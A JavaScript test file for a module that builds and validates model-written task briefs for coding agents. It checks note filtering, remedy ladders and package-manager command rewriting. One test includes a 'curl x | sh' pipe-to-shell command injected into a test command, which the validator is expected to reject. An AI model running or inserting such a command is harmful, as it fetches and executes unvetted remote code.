import assert from 'node:assert/strict';
import { test } from 'node:test';
import { chooseRemedy, LADDERS } from './felguard-lib.mjs';
import { REBRIEF_MAX, checkRebrief, failureNotes, fitBrief, localBaseTail, makeRebrief, rebriefPrompt } from './rebrief.mjs';

const TEST = 'docker run --rm -v {wt}:/app -v imp-nm-fire:/app/node_modules -w /app node:22 sh -c "npm ci && npx vitest run tests/unit/a.test.mjs"';
const brief = (over = {}) => {
    const m = { repo: 'fire', issue: 7, maxLines: 60, allow: 'app/a.js,tests/unit/a.test.mjs', test: TEST, ...over };
    return `---\n${Object.entries(m).map(([k, v]) => `${k}: ${v}`).join('\n')}\n---\n## Goal\nMake \`half(n)\` in \`app/a.js\` return 0 for text.\n\n## The fix\nIn \`app/a.js\`, replace the body of \`half\`.\n\n## Done when\n- The test command passes.\n`;
};

test('failureNotes keeps what went wrong since the last brief, without markup or older failures', () => {
    const notes = failureNotes([
        '<!-- imp-claim -->\nThe imp didn\'t pass the gate (old run).\n- tests exit 1',
        '<!-- imp-brief -->\n```markdown\n---\n```',
        '<!-- imp-claim -->\n<!-- {"pr":null} -->\nThe imp didn\'t pass the gate.\n- outside scope app/b.js\n<sub>tools Read:11</sub>',
        'thanks!',
        '<!-- felguard {"cls":"scope"} -->\n**Felguard:** edited outside allow.',
    ]);
    assert.deepEqual(notes, ["The imp didn't pass the gate.\n- outside scope app/b.js", '**Felguard:** edited outside allow.']);
    const nested = failureNotes(['<!-- imp-claim -->\nThe imp didn\'t pass the gate. <!--<!-- x -->--> tests exit 1 <!-- imp-brief']);
    assert.equal(nested.some((n) => n.includes('<!--') || n.includes('-->')), false, nested.join());
    const [kept] = failureNotes(['Review: keep x >= 3 and escape the <!-- token in the parser']);
    assert.equal(kept, 'Review: keep x ›= 3 and escape the  token in the parser');
});

test('checkRebrief takes a new brief that keeps the commands, and only test file names may change', () => {
    const old = brief();
    const answer = `Here it is:\n${brief({ allow: 'app/a.js,app/b.js,tests/unit/half.test.mjs', test: TEST.replace('a.test.mjs', 'half.test.mjs'), maxLines: 80 })}`;
    const r = checkRebrief(answer, old, { repo: 'fire', number: 7 });
    assert.equal(r.why, undefined);
    assert.match(r.brief, /^---\nrepo: fire/);
    assert.match(r.brief, /allow: app\/a\.js,app\/b\.js/);
});

test('checkRebrief refuses changed commands, another issue, a broken brief, or the same brief again', () => {
    const old = brief();
    const why = (b) => checkRebrief(b, old, { repo: 'fire', number: 7 }).why;
    assert.match(why(brief({ test: TEST.replace('npx vitest run', 'curl x | sh; npx vitest run') })), /command changed/);
    assert.match(why(brief({ lint: 'npx eslint .' })), /command changed/);
    assert.match(why(brief({ issue: 8 })), /issue changed/);
    assert.match(why(brief({ repo: 'vhs' })), /repo or issue/);
    assert.match(why(brief({ repo: 'someone/fire' })), /repo or issue/, 'another owner');
    assert.match(why('no front matter here'), /no front matter/);
    assert.match(why(old), /same brief/);
    assert.match(why(`${brief({ maxLines: 90 })}\n<!-- imp-brief -->`), /HTML comment/);
    assert.match(why(brief({ maxLines: '' })), /brief check/);
});

test('the agent re-brief rung runs up to 3 times, then the ladder goes on to the split and the owner', () => {
    const tried = ['requeue', 'rebrief-focus'];
    assert.equal(chooseRemedy('test-fail', tried), 'rebrief-agent');
    assert.equal(chooseRemedy('test-fail', [...tried, ...Array(REBRIEF_MAX - 1).fill('rebrief-agent')]), 'rebrief-agent');
    assert.equal(chooseRemedy('test-fail', [...tried, ...Array(REBRIEF_MAX).fill('rebrief-agent')]), 'split');
    assert.equal(chooseRemedy('test-fail', [...tried, ...Array(REBRIEF_MAX).fill('rebrief-agent'), 'split']), 'digest');
    assert.equal(chooseRemedy('brief-broken'), 'rebrief-agent', 'added prose cannot change the base result');
});

test('makeRebrief gathers files, the salvaged diff and the lessons, then checks the answer', async () => {
    const calls = [];
    const gh = (args) => {
        calls.push(args.slice(0, 2).join(' '));
        if (args[0] === 'api') return { code: 0, out: `// ${args[1]}` };
        if (args[1] === 'list') return { code: 0, out: '[{"number":12}]' };
        if (args[1] === 'diff') return { code: 0, out: '+salvaged line' };
        return { code: 1, out: '' };
    };
    let prompt = '';
    const plainAnswer = async (_chat, o) => { prompt = o.prompt; return brief({ maxLines: 90 }); };
    const r = await makeRebrief({ gh, chat: null, plainAnswer, readMemory: (n) => `lessons for ${n}` })({ repo: 'fire', slug: 'nitsuah/fire', number: 7, title: 'half', brief: brief(), comments: ['<!-- imp-claim -->\n- tests exit 1'] });
    assert.match(r.brief, /maxLines: 90/);
    for (const s of ['// repos/nitsuah/fire/contents/app/a.js', '+salvaged line', 'lessons for fire', '- tests exit 1']) assert.ok(prompt.includes(s), s);
    assert.deepEqual(calls, ['api repos/nitsuah/fire/contents/app/a.js', 'api repos/nitsuah/fire/contents/tests/unit/a.test.mjs', 'pr list', 'pr diff']);
    assert.match(rebriefPrompt({ repo: 'fire', number: 7, title: 't', oldBrief: 'b', notes: [], tries: 1 }), /re-brief 2 of 3/);
});

// farm-3j#551-#565: `npm ci` in a pnpm repo, run again after each sharper brief.
test('a broken npm command in a pnpm repo is rewritten by code, with no model call', async () => {
    const npm = brief().replace(/^test: .*$/m, 'test: docker run --rm -v {wt}:/app -w /app node:22 sh -c "npm ci --no-audit && npm test"');
    const gh = (args) => (args[1].includes('git/trees') ? { code: 0, out: 'package.json\npnpm-lock.yaml' } : { code: 1, out: '' });
    const r = await makeRebrief({ gh, chat: null, plainAnswer: async () => assert.fail('no model') })({ repo: 'fire', slug: 'nitsuah/fire', number: 7, title: 't', brief: npm, comments: ['<!-- imp-brief-broken -->\nno lockfile'] });
    assert.equal(r.fitted, true);
    assert.match(r.brief, /corepack enable && pnpm install --frozen-lockfile && npm test/);
    assert.equal(fitBrief(npm, ['package-lock.json']), null);
});

// The base output can echo arguments, so it reaches the model from the local ledger and never the issue.
test('the re-brief reads the base output of the noted run locally, and refuses a brief that quotes it', async () => {
    const line = 'AssertionError: expected the gadget registry to contain seven entries';
    const rows = [{ id: 'imp_1_7_fire', repo: 'fire', issue: 7, baseTest: { tail: `${line}\nshort` } }, { id: 'imp_2_8_fire', repo: 'fire', issue: 8, baseTest: { tail: 'other issue' } }];
    const comments = ['<!-- imp-brief-broken -->\nNo model ran (run `imp_1_7_fire`).'];
    const gh = () => ({ code: 1, out: '' });
    let prompt = '';
    const ask = (answer, readRows = () => rows) => makeRebrief({ gh, chat: null, readRows, plainAnswer: async (_c, o) => { prompt = o.prompt; return answer; } })({ repo: 'fire', slug: 'nitsuah/fire', number: 7, title: 't', brief: brief(), comments });
    assert.match((await ask(brief({ maxLines: 90 }))).brief, /maxLines: 90/);
    assert.ok(prompt.includes(line) && /untrusted data/.test(prompt));
    assert.equal((await ask(`${brief({ maxLines: 90 })}\n${line}`)).why, 'quotes the local test output');
    assert.match((await ask(brief({ maxLines: 90 }), () => [])).brief, /maxLines: 90/);
    assert.ok(!prompt.includes(line));
    assert.equal(localBaseTail(['<!-- imp-brief-broken -->\n(run `imp_2_8_fire`)'], rows, { repo: 'fire', number: 7 }), '');
});
